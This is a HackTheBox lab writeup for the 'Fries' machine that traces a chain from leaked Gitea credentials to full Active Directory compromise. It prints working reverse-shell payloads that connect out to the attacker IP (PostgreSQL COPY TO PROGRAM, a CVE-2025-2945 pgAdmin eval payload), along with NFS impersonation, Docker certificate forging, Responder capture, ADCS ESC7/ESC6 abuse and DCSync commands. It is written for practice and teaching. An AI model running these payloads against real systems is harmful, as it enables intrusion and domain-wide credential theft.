---
title: "Fries — HackTheBox Writeup (Windows Hard)"
published: 2026-09-10
description: "Writeup for the Fries machine on HackTheBox — Windows Hard. Chain: Gitea source leak → pgAdmin CVE-2025-2945 RCE → NFS UID/GID confusion → Docker TLS certificate forging → PWM credential cracking → LDAP credential capture → gMSA abuse → ADCS ESC7/ESC6 → DCSync."
image: "/assets/images/writeups/fries/cover.png"
tags: [HackTheBox, Active Directory, Windows, Hard, Docker, NFS, ADCS, ESC7, ESC6, pgAdmin, PWM, DCSync]
category: Writeups
draft: false
---

:::note
As is common in real-life pentests, you will start the Fries box with credentials for the following account: `d.cooper@fries.htb` / `D4LE11maan!!`
:::

## Overview

**Fries** is a Hard Windows machine from HackTheBox that combines web exploitation, container abuse, NFS misconfigurations, and Active Directory Certificate Services (ADCS) attacks. Initial access starts from a Gitea source code repository found via subdomain enumeration. Leaked credentials in the commit history lead to a pgAdmin instance vulnerable to CVE-2025-2945, giving RCE inside a Docker container. From there, SSH access to the underlying Linux host is obtained, which exposes an insecure NFS export. Abusing a combined UID/GID confusion attack over NFS grants access to the Docker daemon's TLS certificates, which are forged to authenticate as a privileged Docker client and mount the host filesystem. A leaked PWM configuration file yields a crackable password hash, giving admin access to the PWM web interface. Redirecting its LDAP configuration to an attacker-controlled server captures cleartext domain credentials via Responder. From there, a readable GMSA password leads into ADCS, where CA permission abuse (ESC7) is used to enable ESC6, forge an Administrator certificate, grant DCSync rights, and fully compromise the domain.

**Topics covered:**

- Subdomain enumeration and Gitea source code / commit history analysis
- **pgAdmin CVE-2025-2945** — RCE via unsafe `eval()` in the query tool / cloud deployment endpoints
- Docker container enumeration for leaked environment credentials
- **NFS UID/GID confusion** — impersonating a user and group over NFS to read root-owned files
- **Docker TLS client impersonation** — forging a client certificate from a leaked CA to control the Docker daemon
- Pivoting into an internal network with **Ligolo-ng**
- PWM (Password Self Service) configuration file analysis and bcrypt cracking
- LDAP credential interception via Responder
- BloodHound Active Directory enumeration and **GMSA password reading**
- **ADCS ESC7** — CA `ManageCa` access right abused to enable **ESC6** (`EDITF_ATTRIBUTESUBJECTALTNAME2`)
- **PassTheCert** and **DCSync** to fully compromise the domain

![Fries Cover](/assets/images/writeups/fries/cover.png)

---

## Initial Access

### Nmap

```bash
$ nmap -sV -sC -Pn 10.129.244.72 -reason -oN nmap.txt
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-16 15:10 +0100
Nmap scan report for 10.129.244.72
Host is up, received user-set (0.18s latency).
Not shown: 984 filtered tcp ports (no-response)
PORT     STATE SERVICE       REASON          VERSION
22/tcp   open  ssh           syn-ack ttl 62  OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
53/tcp   open  domain        syn-ack ttl 127 Simple DNS Plus
80/tcp   open  http          syn-ack ttl 62  nginx 1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://fries.htb/
88/tcp   open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-08-16 21:11:05Z)
135/tcp  open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: fries.htb, Site: Default-First-Site-Name)
443/tcp  open  ssl/http      syn-ack ttl 62  nginx 1.18.0 (Ubuntu)
| ssl-cert: Subject: commonName=pwm.fries.htb/organizationName=Fries Foods LTD/stateOrProvinceName=Madrid/countryName=SP
445/tcp  open  microsoft-ds? syn-ack ttl 127
464/tcp  open  kpasswd5?     syn-ack ttl 127
593/tcp  open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP
2179/tcp open  vmrdp?        syn-ack ttl 127
3268/tcp open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP
3269/tcp open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP
5985/tcp open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: DC01; OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
|_clock-skew: mean: 7h00m00s, deviation: 0s, median: 6h59m59s
```

The scan reveals a mixed Linux/Windows environment: a Linux host fronting the web services (SSH, nginx) alongside a full Active Directory Domain Controller (Kerberos, LDAP, SMB, RPC). The SSL certificate on port 443 leaks a subdomain, `pwm.fries.htb`.

Generating and adding the hosts file:

```bash
┌──(tazarni㉿tazarni)-[~/CTF/HTB/vip_plus/fries]
└─$ nxc smb 10.129.244.72 --generate-hosts-file hosts
SMB         10.129.244.72   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:fries.htb) (signing:True) (SMBv1:None) (Null Auth:True)

┌──(tazarni㉿tazarni)-[~/CTF/HTB/vip_plus/fries]
└─$ cat hosts
10.129.244.72     DC01.fries.htb fries.htb DC01

┌──(tazarni㉿tazarni)-[~/CTF/HTB/vip_plus/fries]
└─$ cat hosts | sudo tee -a /etc/hosts
10.129.244.72     DC01.fries.htb fries.htb DC01
```

First I check anonymous access on SMB and test the provided credentials there:

![Testing provided creds against SMB](/assets/images/writeups/fries/image.png)

None of them work, so let's move on to further enumeration. SSH is open and a web application is running on port `80`. The provided creds don't work over SSH either, so let's look at the web app.

### Web Application Enumeration

![Flask-style 404 page](/assets/images/writeups/fries/image-1.png)

The 404 page looks like the default Flask 404 page. The web app itself is just a static page, and directory fuzzing with gobuster turns up nothing interesting:

![Static Fries homepage](/assets/images/writeups/fries/image-2.png)

### Subdomain Enumeration

```bash
$ ffuf -u http://10.129.244.72 -H 'Host: FUZZ.fries.htb' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac

code                    [Status: 200, Size: 13593, Words: 1048, Lines: 272, Duration: 204ms]
```

Another subdomain `code` is found, hosting Gitea.

:::note
**Gitea** is a lightweight, open-source, self-hosted Git service written in Go — a self-hosted alternative to GitHub or GitLab.
:::

### Gitea Enumeration

![Gitea login page](/assets/images/writeups/fries/image-3.png)

Gitea version: `1.22.6`.

![Gitea version disclosure](/assets/images/writeups/fries/image-4.png)

Two usernames are enumerated:

```
dale
administrator
```

I save these to a `users.txt` so any credentials found later can be sprayed against them. Since I already have creds provided in the lab, I try logging in to Gitea with them:

![Logging in with d.cooper creds](/assets/images/writeups/fries/image-5.png)

Successfully logged in as `d.cooper@fries.htb`. There's a repository:

![Fries repository listing](/assets/images/writeups/fries/image-6.png)

![Repository contents](/assets/images/writeups/fries/image-7.png)

This repository contains the `Fries` main website seen earlier on `fries.htb`. The `README.md` has some useful information:

![README.md contents](/assets/images/writeups/fries/image-8.png)

A machine account username `svc` and another subdomain, `db-mgmt05.fries.htb`.

I didn't find much else in the source code, but looking at the `.gitignore` history, exposed credentials for PostgreSQL were still present in the commit history:

![Leaked credentials in git history](/assets/images/writeups/fries/image-9.png)

```bash
DATABASE_URL=postgresql://root:PsqLR00tpaSS11@172.18.0.3:5432/ps_db
SECRET_KEY=y0st528wn1idjk3b9a
```

### pgAdmin Enumeration

The subdomain `db-mgmt05.fries.htb` is running pgAdmin.

:::note
**pgAdmin** is a free, open-source GUI used to manage and administer PostgreSQL databases.
:::

![pgAdmin login page](/assets/images/writeups/fries/image-10.png)

I try `d.cooper@fries.htb`'s creds and log in successfully:

![Logged into pgAdmin](/assets/images/writeups/fries/image-11.png)

When trying to access Servers, it prompts for a password:

![pgAdmin server connection password prompt](/assets/images/writeups/fries/image-12.png)

This must be the one found earlier in the Gitea commit history, and it works:

![Connected to the PostgreSQL server](/assets/images/writeups/fries/image-13.png)

I query the database for stored credentials and enumerate users, but find nothing interesting. Let's test for code execution.

### PostgreSQL Code Execution

First, verify command execution works with a time delay:

![Time-delay confirming command execution](/assets/images/writeups/fries/image-14.png)

Command execution confirmed. Test connectivity back to my machine:

```sql
COPY (SELECT '') TO PROGRAM 'bash -c "cat < /dev/tcp/10.10.15.239/1337"'
```

![Connection callback received](/assets/images/writeups/fries/image-15.png)

Get a reverse shell:

```sql
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/10.10.15.239/1337 0>&1"';
```

![Reverse shell from PostgreSQL](/assets/images/writeups/fries/image-16.png)

This lands on the PostgreSQL container itself. Local enumeration there turns up nothing interesting, but going back to pgAdmin reveals its version:

![pgAdmin version disclosure](/assets/images/writeups/fries/image-17.png)

### pgAdmin CVE-2025-2945 (RCE)

pgAdmin `9.1` is vulnerable to **CVE-2025-2945 (RCE)**.

:::note
**CVE-2025-2945 (RCE):** Authenticated attackers can pass malicious parameters to Python's `eval()` via specific query tool and cloud deployment endpoints, executing arbitrary server-side code. ([vulhub PoC](https://github.com/vulhub/vulhub/blob/master/pgadmin/CVE-2025-2945/README.md), [technical writeup](https://www.sentinelone.com/vulnerability-database/cve-2025-2945/))
:::

The vulnerability is in the `/sqleditor/query_tool/download` endpoint. To trigger it, click **Save Results to file** on the Query Tool's toolbar (or press `F8`):

![Query Tool toolbar — Save Results to file](/assets/images/writeups/fries/image-18.png)

Intercept the request with Burp and send it to Repeater. The POST request with the revshell payload:

```json
{"filename":"data-1786901760164.csv","query_commited":"(lambda s: (s.connect(('10.10.15.239',4444)), __import__('os').dup2(s.fileno(),0), __import__('os').dup2(s.fileno(),1), __import__('os').dup2(s.fileno(),2), __import__('subprocess').call(['/bin/sh','-i'])))(__import__('socket').socket(__import__('socket').AF_INET, __import__('socket').SOCK_STREAM))"}
```

![Burp Repeater with RCE payload](/assets/images/writeups/fries/image-19.png)

![RCE callback confirmed](/assets/images/writeups/fries/image-20.png)

Successfully landed a shell as `pgadmin`:

```
HOSTNAME=cb46692a4590
PGADMIN_DEFAULT_PASSWORD=Friesf00Ds2025!!
PGADMIN_DEFAULT_EMAIL=admin@fries.htb
SERVER_SOFTWARE=gunicorn/22.0.0
PWD=/pgadmin4
```

New password found: `Friesf00Ds2025!!`.

### SSH Access as svc & Local Enumeration

With this password, I test SSH login as `svc`, the account enumerated earlier in the Gitea repo:

```bash
$ ssh svc@fries.htb
```

![SSH login as svc](/assets/images/writeups/fries/image-21.png)

Successfully logged in. I find these folders:

![Folder listing on the host](/assets/images/writeups/fries/image-22.png)

The one that stands out is `certs`, owned by `root` and group `infra managers`. `svc` is not a member of that group, so it can't be read directly. Let's see who is:

```bash
svc@web:~$ getent group "infra managers"
infra managers:*:59605603:d.cooper,m.hannigan,d.wilson

svc@web:~$ getent passwd d.cooper
d.cooper:*:59602614:59600513:Dale Cooper:/home/d.cooper:/bin/bash
```

Enumerating running processes shows NFS is running, along with `timesyncd` and `sssd`, which indicates this Linux host is domain-joined:

![NFS service and sssd running](/assets/images/writeups/fries/image-23.png)

![sssd domain-joined indicators](/assets/images/writeups/fries/image-24.png)

---

## NFS UID/GID Confusion

NFS port enumeration:

![NFS listening on port 2049](/assets/images/writeups/fries/image-25.png)

It's listening on all interfaces, which means it could be reached remotely, but a direct nmap scan shows it filtered from outside:

```bash
$ nmap -p 2049 10.129.44.186
PORT     STATE    SERVICE
2049/tcp filtered nfs
```

This indicates firewalling is in place between the external and internal network segments:

![Firewall filtering confirmed](/assets/images/writeups/fries/image-26.png)

Checking the exports confirms the share is wide open, relying purely on client-supplied UID/GID for access control:

```bash
svc@web:~$ cat /etc/exports
/srv/web.fries.htb *(rw,no_subtree_check,insecure)
```

:::note
The `no_subtree_check` option in NFS (`/etc/exports`) disables the server's verification that an accessed file actually resides within the exported subdirectory.
:::

### Pivoting with Ligolo-ng

To reach the internal network where NFS is actually exposed (`192.168.100.0/24`), I pivot with Ligolo-ng.

Setting up the local tun interface:

```bash
sudo ip tuntap add mode tun dev ligolo
sudo ip link set dev ligolo up
sudo ip route add 192.168.100.0/24 dev ligolo
```

Start the Ligolo proxy:

```bash
sudo ./proxy -laddr 0.0.0.0:11601 -selfcert
```

After transferring the Ligolo agent to the box, connect it back:

```bash
./agent -connect 10.10.15.239:11601 -ignore-cert
```

The tunnel is now configured:

![Ligolo tunnel established](/assets/images/writeups/fries/image-27.png)

I can now access the internal network:

```bash
$ showmount -e 192.168.100.2
Export list for 192.168.100.2:
/srv/web.fries.htb *
```

The host's own interfaces confirm the internal segment:

```bash
svc@web:~$ ip a
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    inet 192.168.100.2/24 brd 192.168.100.255 scope global eth0
```

### Exploiting the UID/GID Confusion

:::note
Explanation from the HTB official writeup: user confusion attacks typically involve impersonating a user by matching their UID. However, access to `certs` here is controlled by group membership, not just the user. Simply impersonating `d.cooper`'s UID wouldn't grant access unless the correct GID is also present. To overcome this, we combine a user confusion attack with a group confusion attack.
:::

First, create a group on the attack host with the same GID as `infra managers`:

```bash
$ sudo groupadd -g 59605603 attacker
```

Then create a user with the same UID as `d.cooper`, assigned to that group:

```bash
$ sudo useradd -u 59602614 -g 59605603 -m attacker
useradd warning: attacker's uid 59602614 outside of the UID_MIN 1000 and UID_MAX 60000 range.
```

The warning is because `useradd` enforces UID limits from `/etc/login.defs`. Raise the max:

```bash
sudo sed -i 's/^UID_MAX.*/UID_MAX 600100000/' /etc/login.defs
```

Confirm the mapping:

```bash
$ cat /etc/passwd | grep attacker
attacker:x:59602614:59605603::/home/attacker:/bin/sh
```

Add the user to `sudo` so it can mount NFS shares locally:

```bash
$ sudo usermod -aG sudo attacker
```

Set a password and switch to the new user:

```bash
$ sudo passwd attacker
$ su attacker
```

Now mount the share:

```bash
$ mkdir share
$ sudo mount -t nfs -o nolock,nfsvers=3 192.168.100.2:/srv/web.fries.htb ./share
$ ls -al share/certs
total 32
drwxrwx--- 2 root attacker 4096 May 26  2025 .
drw-r-xr-x 5  655 root     4096 May 28  2025 ..
-rw-r----- 1 root attacker 1704 Aug 20  2026 ca-key.pem
-rw-r----- 1 root attacker 1115 Aug 20  2026 ca.pem
-rw-r----- 1 root attacker 1115 Aug 20  2026 server-cert.pem
-rw-r----- 1 root attacker  940 Aug 20  2026 server.csr
-rw-r----- 1 root attacker 1704 Aug 20  2026 server-key.pem
-rw-r----- 1 root attacker  205 Aug 20  2026 server-openssl.cnf
```

Since our local user now matches `d.cooper:infra managers` by UID/GID, the NFS server treats us as a legitimate group member. This is the core of the UID/GID confusion: any binary placed in the world-writable `shared` folder and given the SUID bit would execute with those effective privileges, but since I just need to read `certs`, it's simpler to copy its contents out directly:

```bash
$ cat ca-key.pem | sudo tee /tmp/certs/ca-key.pem > /dev/null
$ cat ca.pem | sudo tee /tmp/certs/ca.pem > /dev/null
$ cat server-cert.pem | sudo tee /tmp/certs/server-cert.pem > /dev/null
$ cat server.csr | sudo tee /tmp/certs/server.csr > /dev/null
$ cat server-key.pem | sudo tee /tmp/certs/server-key.pem > /dev/null
$ cat server-openssl.cnf | sudo tee /tmp/certs/server-openssl.cnf > /dev/null
```

![Certs copied successfully](/assets/images/writeups/fries/image-28.png)

Inspecting the server certificate:

```bash
$ openssl x509 -in server-cert.pem -noout -text | grep -E "(Subject:|Issuer:|DNS:|IP Address:|Not After|TLS Web)"
        Issuer: CN=DockerCA
            Not After : May 12 16:13:37 2126 GMT
        Subject: CN=fries
                DNS:web, IP Address:127.0.0.1
```

![Server certificate details](/assets/images/writeups/fries/image-29.png)

`CN=DockerCA` is the standard configuration for securing a Docker daemon over TLS (port `2376`). Confirmation:

```bash
svc@web:~$ cat /etc/systemd/system/docker.service
ExecStart=/usr/bin/dockerd -H fd:// --containerd=/run/containerd/containerd.sock --authorization-plugin=authz-broker \
    --tlsverify \
    --tlscacert=/etc/docker/certs/ca.pem \
    --tlscert=/etc/docker/certs/server-cert.pem \
    --tlskey=/etc/docker/certs/server-key.pem \
    -H=127.0.0.1:2376
```

To interact with the Docker daemon we need a valid client certificate, and since we just leaked the CA key pair, we can forge one.

---

## Forging a Docker Client Certificate

Zip the leaked certs and transfer them to the attack box:

```bash
zip certs.zip ca-key.pem ca.pem server-cert.pem server.csr server-key.pem server-openssl.cnf
```

![Certs uploaded to attack host](/assets/images/writeups/fries/image-30.png)

**Step 1 — Generate a client private key:**

```bash
openssl genrsa -out key.pem 4096
```

**Step 2 — Create a CSR:**

```bash
openssl req -subj '/CN=root' -new -key key.pem -out client.csr
```

**Step 3 — Extensions config file:**

```bash
echo "extendedKeyUsage = clientAuth" > extfile-client.cnf
```

**Step 4 — Sign the client cert with the leaked CA:**

```bash
openssl x509 -req -days 365 -sha256 \
  -in client.csr \
  -CA ca.pem \
  -CAkey ca-key.pem \
  -CAcreateserial \
  -out cert.pem \
  -extfile extfile-client.cnf
```

**Step 5 — Clean up and secure permissions:**

```bash
chmod 0400 key.pem
chmod 0444 cert.pem
rm client.csr extfile-client.cnf
```

**Step 6 — Test the connection to Docker:**

```bash
docker --tlsverify \
  --tlscacert=ca.pem \
  --tlscert=cert.pem \
  --tlskey=key.pem \
  -H tcp://127.0.0.1:2376 ps
```

![Successful docker ps as a trusted client](/assets/images/writeups/fries/image-31.png)

Set up environment variables to avoid typing the flags every time:

```bash
export DOCKER_HOST="tcp://127.0.0.1:2376"
export DOCKER_TLS_VERIFY="1"
export DOCKER_CERT_PATH="/tmp/certs"
```

Now I have shell access to any running container by mounting the host filesystem, including Gitea and the web app's own container:

```bash
docker run -it --rm -v /:/mnt gitea/gitea:1.22.6 bash
docker run -it --rm -v /:/mnt fries-web bash
```

![Container shell with host mounted](/assets/images/writeups/fries/image-32.png)

With some local enumeration on it, I find the user flag:

![User flag found](/assets/images/writeups/fries/image-33.png)

**User flag captured!**

---

## Privilege Escalation

There's a folder named `scripts` in the mounted host root that looks handy:

![scripts folder listing](/assets/images/writeups/fries/image-34.png)

Everything inside looks unremarkable except the `pwm` folder:

```
fec0de493f34:/mnt/root/scripts# tree pwm/
pwm/
├── config
│   ├── LocalDB
│   │   └── xodus
│   │       ├── 00000000000.xd
│   │       ├── 00000000800.xd
│   │       ├── 00000000g00.xd
│   │       ├── README.TXT
│   │       ├── xd.lck
│   │       └── xodus.open
│   ├── PwmConfiguration.xml
│   ├── applicationPath.lock
│   ├── backup
│   │   └── PwmConfiguration.xml-backup
│   ├── logs
│   └── temp
└── pwm-workpath

7 directories, 21 files
```

:::note
**PWM (Password Self Service)** is an open-source Java-based self-service password management system commonly used with LDAP/Active Directory.
:::

### Cracking the PWM Config Password Hash

Inside `PwmConfiguration.xml` there's a `pwm.securityKey` and a bcrypt hash protecting the configuration editor:

![pwm.securityKey value](/assets/images/writeups/fries/image-35.png)

![configPasswordHash value](/assets/images/writeups/fries/image-36.png)

```bash
$ john --wordlist=/usr/share/wordlists/rockyou.txt svc_infra.hash
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
rockon!          (?)
1g 0:00:00:01 DONE
```

There's also an AD user reference, `svc_infra`:

![svc_infra reference in config](/assets/images/writeups/fries/image-37.png)

And another domain name in the config:

```xml
<value>https://pwm.fries.htb:8443/pwm</value>
```

Port `8443` is open on `192.168.100.2`:

```bash
$ nmap -p 8443 192.168.100.2
8443/tcp open  https-alt
```

Add the hostname and visit it:

```
192.168.100.2     pwm.fries.htb
```

![PWM configuration manager login](/assets/images/writeups/fries/image-38.png)

The config manager login only requires a password — I try the cracked `rockon!`:

![Testing cracked password on PWM config login](/assets/images/writeups/fries/image-39.png)

Logged in successfully, with permissions to import a configuration:

![PWM config import permissions](/assets/images/writeups/fries/image-40.png)

`PwmConfiguration.xml` also had a comment noting that if a new configuration is uploaded with `storePlaintextValues` set to `true`, LDAP credentials get stored and tested in cleartext.

### PWM LDAP Redirect → Responder

I can edit **LDAP URLs**, so I point it to my own IP to intercept connections:

![Editing LDAP URL in PWM](/assets/images/writeups/fries/image-41.png)

![LDAP URL changed to attacker IP](/assets/images/writeups/fries/image-42.png)

Start Responder:

```bash
sudo responder -I tun0 -v
```

Click **Test LDAP Profile**:

![Test LDAP Profile button](/assets/images/writeups/fries/image-43.png)

![Triggering the LDAP test connection](/assets/images/writeups/fries/image-44.png)

Successfully captured cleartext credentials:

```
svc_infra : m6tneOMAh5p0wQ0d
```

![Cleartext LDAP credentials captured in Responder](/assets/images/writeups/fries/image-45.png)

Now I have a foothold on the AD domain.

### BloodHound

With domain credentials, I run BloodHound ingestion:

```bash
$ bloodhound-python -u svc_infra -p 'm6tneOMAh5p0wQ0d' -d fries.htb -ns 10.129.244.72 -c All --zip
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: fries.htb
INFO: Found 2 computers
INFO: Found 19 users
INFO: Found 54 groups
INFO: Compressing output into 20260823164433_bloodhound.zip
```

Uploading the data to BloodHound, `svc_infra` has `ReadGMSAPassword` on `GMSA_CA_prod$`, which is a member of `REMOTE MANAGEMENT USERS`:

![ReadGMSAPassword edge found](/assets/images/writeups/fries/image-46.png)

![GMSA_CA_prod membership in Remote Management Users](/assets/images/writeups/fries/image-47.png)

### Reading the GMSA Password

```bash
$ nxc ldap 10.129.244.72 -u svc_infra -p 'm6tneOMAh5p0wQ0d' --gmsa
LDAP        10.129.244.72   389    DC01             [+] fries.htb\svc_infra:m6tneOMAh5p0wQ0d
LDAP        10.129.244.72   389    DC01             [*] Getting GMSA Passwords
LDAP        10.129.244.72   389    DC01             Account: gMSA_CA_prod$        NTLM: 1be70aa7a632cd28036169c6038a92a5     PrincipalsAllowedToReadPassword: svc_infra
```

![GMSA NTLM hash retrieved](/assets/images/writeups/fries/image-48.png)

With this NTLM hash, I can authenticate as `gMSA_CA_prod$` over WinRM (member of Remote Management Users):

![WinRM access as gMSA_CA_prod$](/assets/images/writeups/fries/image-49.png)

![User enumeration on the DC](/assets/images/writeups/fries/image-50.png)

Nothing else interesting on the box, but this account's name strongly hints at ADCS privileges.

---

## ADCS — ESC7 → ESC6

```bash
$ certipy find -u 'gMSA_CA_prod$@fries.htb' -hashes '1be70aa7a632cd28036169c6038a92a5' -dc-ip 10.129.244.72 -vulnerable -stdout
[*] Found 1 certificate authority
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : fries-DC01-CA
    DNS Name                            : DC01.fries.htb
    Permissions
      Access Rights
        ManageCa                        : FRIES.HTB\gMSA_CA_prod
                                          FRIES.HTB\Domain Admins
                                          FRIES.HTB\Enterprise Admins
                                          FRIES.HTB\Administrators
        Enroll                          : FRIES.HTB\gMSA_CA_prod
                                          FRIES.HTB\Domain Users
                                          FRIES.HTB\Domain Computers
                                          FRIES.HTB\Authenticated Users
    [+] User ACL Principals             : FRIES.HTB\gMSA_CA_prod
    [!] Vulnerabilities
      ESC7                              : User has dangerous permissions.
Certificate Templates                   : [!] Could not find any certificate template
```

`gMSA_CA_prod` holds the **`ManageCa`** access right on the CA (`fries-DC01-CA`), which is the core permission behind **ESC7**.

:::note
**`ManageCa` (CA Administrator):** grants extensive control over the CA, including modifying its configuration (e.g. which templates are published), assigning CA roles (such as Certificate Manager), and starting/stopping the service.
:::

### Exploitation Steps (ESC7 Chain)

**1. Grant `ManageCertificates` to `gMSA_CA_prod`** — add it as a Certificate Manager:

```bash
$ certipy ca -ca 'fries-DC01-CA' -u 'gMSA_CA_prod$@fries.htb' -hashes '1be70aa7a632cd28036169c6038a92a5' -dc-ip 10.129.244.72 -add-officer 'gMSA_CA_prod$'
[*] Successfully added officer 'gMSA_CA_prod$' on 'fries-DC01-CA'
```

**2. Enable the `SubCA` template:**

```bash
$ certipy ca -ca 'fries-DC01-CA' -u 'gMSA_CA_prod$@fries.htb' -hashes '1be70aa7a632cd28036169c6038a92a5' -dc-ip 10.129.244.72 -enable-template SubCA
[*] Successfully enabled 'SubCA' on 'fries-DC01-CA'
```

**3. Request a certificate as Administrator** using `SubCA`:

```bash
$ certipy req -ca 'fries-DC01-CA' -u 'gMSA_CA_prod$@fries.htb' -hashes '1be70aa7a632cd28036169c6038a92a5' -dc-ip 10.129.244.72 -template SubCA -upn 'Administrator@fries.htb'
[*] Request ID is 43
[-] Got error while requesting certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
```

`CERTSRV_E_TEMPLATE_DENIED` indicates a restriction on enrolling for `SubCA`. Querying the registry over WinRM:

![Registry query showing group membership](/assets/images/writeups/fries/image-51.png)

`gMSA_CA_prod$` is a member of **`BUILTIN\Certificate Service DCOM Access`**. Checking the explicit CA security permissions:

```bash
certutil -getreg CA\Security
```

![CA security descriptor showing explicit Deny](/assets/images/writeups/fries/image-52.png)

**Explicit Deny on Officer rights:** in Windows ACLs, an explicit **Deny** always takes precedence over an **Allow**. Even after adding the officer role via Certipy, this deny rule prevents `gMSA_CA_prod$` from approving/issuing its own pending certificate requests. However, since it still has **CA Administrator** rights, it has write access to the CA configuration — enough to flip a CA policy flag and enable **ESC6** instead (`EDITF_ATTRIBUTESUBJECTALTNAME2`).

### Enabling ESC6 on the CA

Using `Certify.exe` uploaded to the box:

```powershell
.\Certify.exe manage-ca --ca "DC01.fries.htb\fries-DC01-CA" --esc6
```

![Certify.exe enabling ESC6 flag](/assets/images/writeups/fries/image-53.png)

Confirming the flag is now active:

```bash
$ certipy find -u 'gMSA_CA_prod$@fries.htb' -hashes '1be70aa7a632cd28036169c6038a92a5' -dc-ip 10.129.244.72 -stdout -vulnerable
```

![ESC6 vulnerability now flagged](/assets/images/writeups/fries/image-54.png)

:::note
**ESC6** — when `EDITF_ATTRIBUTESUBJECTALTNAME2` is enabled on an Enterprise CA, requesters can supply arbitrary Subject Alternative Names (`san:upn=administrator@corp.local&sid=S-1-X-...`) in the certificate request attributes, and the CA will honor them even when the template itself doesn't allow enrollee-supplied subjects.
:::

### ESC6 Exploitation

Request a certificate for the domain Administrator by supplying a forged UPN and SID:

```bash
$ certipy req -u svc_infra -p 'm6tneOMAh5p0wQ0d' -dc-ip 10.129.244.72 -ca fries-DC01-CA -template 'User' -upn 'administrator@fries.htb' -sid 'S-1-5-21-858338346-3861030516-3975240472-500'
```

![Certificate request granted for Administrator](/assets/images/writeups/fries/image-55.png)

Extract the certificate and private key:

```bash
$ certipy cert -pfx administrator.pfx -nokey -out administrator.crt
$ certipy cert -pfx administrator.pfx -nocert -out administrator.key
```

### PassTheCert → DCSync

```bash
$ python3 /home/tazarni/tools/AD-tools/PassTheCert/Python/passthecert.py \
  -action modify_user \
  -crt administrator.crt \
  -key administrator.key \
  -domain fries.htb \
  -dc-ip 10.129.244.72 \
  -target 'gMSA_CA_prod$' \
  -elevate
[*] Granted user 'gMSA_CA_prod$' DCSYNC rights!
```

With DCSync rights granted to `gMSA_CA_prod$`, dump the Administrator's credentials:

```bash
$ impacket-secretsdump -hashes :1be70aa7a632cd28036169c6038a92a5 'fries.htb/gMSA_CA_prod$@10.129.244.72' -just-dc-user Administrator
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:a773cb05d79273299a684a23ede56748:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:6d4a7749effdd00cdbb6370c3cbf3601711549ca661b4237092a8a9bbe388f45
```

Full admin access to the domain:

![Administrator access achieved](/assets/images/writeups/fries/image-56.png)

**Root flag captured!**

---

## Summary

The attack chain on Fries moves through five distinct environments: the public web app, a leaked Gitea repository, a vulnerable pgAdmin container, the underlying Linux host via NFS and Docker, and finally the Active Directory domain itself.

1. Subdomain enumeration uncovers Gitea, whose commit history leaks PostgreSQL credentials.
2. The pgAdmin instance reachable with those credentials is vulnerable to **CVE-2025-2945**, giving container RCE.
3. Leaked container environment variables give SSH access to the host as `svc`.
4. An insecure NFS export is abused with a combined **UID/GID confusion** attack to read Docker's leaked CA key pair.
5. The CA key pair is used to **forge a Docker TLS client certificate**, granting full control of the Docker daemon and, through a bind-mounted host filesystem, the user flag.
6. A leaked **PWM** configuration file yields a crackable bcrypt hash, giving access to PWM's admin interface.
7. Redirecting PWM's LDAP configuration to Responder captures **cleartext domain credentials** for `svc_infra`.
8. `svc_infra` can read the password of the **`gMSA_CA_prod$`** GMSA account via BloodHound-mapped `ReadGMSAPassword`.
9. `gMSA_CA_prod$` has the `ManageCa` right on the CA (**ESC7**), which is leveraged — after hitting an explicit Deny on Certificate Manager rights — to flip the `EDITF_ATTRIBUTESUBJECTALTNAME2` flag and enable **ESC6**.
10. ESC6 is used to forge an Administrator certificate, which grants DCSync rights via **PassTheCert**, leading to full domain compromise.
